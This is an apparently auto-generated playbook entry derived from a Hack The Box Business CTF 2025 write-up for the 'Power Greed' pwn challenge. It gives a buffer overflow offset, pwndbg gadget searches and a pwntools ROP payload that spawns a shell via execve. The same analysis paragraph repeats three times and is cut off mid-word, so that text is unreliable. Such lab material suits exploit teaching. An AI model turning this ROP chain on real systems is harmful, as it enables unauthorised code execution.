# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12DFB5EF276E50B1`
> Repository: hackthebox/business-ctf-2025
> Original path: pwn/Power Greed/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/Power%20Greed/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Power Greed ​ 5th Feb 2025 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Concept

Power Greed ​ 5th Feb 2025 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Debugging

## Tools

python, gdb, checksec, file

## Phases

### analysis: Understanding the ROP chain

We can easily find the offset at 0x38 bytes, but after that, we need to do something useful with the overflow. The binary is statically linked, meaning we can't leak an address and perform a ret2libc attack, thus leaving us wit the option of crafting a minimal rop-chain to call execve("/bin/sh", 0, 0);. To call a system function we need some things: We need to set these registers in order to call the function. Searching for useful gadgets, we can find these: Luckily, all gadgets are present in t

```c
rax |  Function  |         rdi          |           rsi            |           rdx
59  | sys_execve | const char *filename | const char *const argv[] | const char *const envp[]
```

### analysis: Understanding the ROP chain (command 2)

We can easily find the offset at 0x38 bytes, but after that, we need to do something useful with the overflow. The binary is statically linked, meaning we can't leak an address and perform a ret2libc attack, thus leaving us wit the option of crafting a minimal rop-chain to call execve("/bin/sh", 0, 0);. To call a system function we need some things: We need to set these registers in order to call the function. Searching for useful gadgets, we can find these: Luckily, all gadgets are present in t

```c
pwndbg> rop --grep "pop rax ; ret"
0x000000000042adab : pop rax ; ret
    
pwndbg> rop --grep "pop rdi ; pop rbp ; ret"
0x0000000000402bd8 : pop rdi ; pop rbp ; ret

pwndbg> rop --grep "pop rsi ; pop rbp ; ret"
0x000000000040c002 : pop rsi ; pop rbp ; ret

pwndbg> rop --grep "pop rdx ; xor eax, eax"
0x000000000046f4dc : pop rdx ; xor eax, eax ; pop rbx ; pop r12 ; pop r13 ; pop rbp ; ret

pwndbg> rop --grep "syscall"
0x000000000040141a : syscall 
    
pwndbg> find 0x480000, 0x490000, "/bin/sh"
0x481778
1 pattern found.
pwndbg> x/s 0x481778
0x481778:       "/bin/sh"
```

### analysis: Understanding the ROP chain (command 3)

We can easily find the offset at 0x38 bytes, but after that, we need to do something useful with the overflow. The binary is statically linked, meaning we can't leak an address and perform a ret2libc attack, thus leaving us wit the option of crafting a minimal rop-chain to call execve("/bin/sh", 0, 0);. To call a system function we need some things: We need to set these registers in order to call the function. Searching for useful gadgets, we can find these: Luckily, all gadgets are present in t

```python
payload = flat({ 
  0x38: p64(pop_rdi_pop_rbp_ret) + p64(bin_sh) + p64(0) + 
        p64(pop_rsi_pop_rbp_ret) + p64(0)*2 +
        p64(pop_rdx_xor_eax_pop_rbx_pop_r12_pop_r13_pop_rbp_ret) + p64(0)*5 +
        p64(pop_rax_ret) + p64(0x3b) +
        p64(syscall)
})
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `pwn/Power Greed/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/Power%20Greed/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
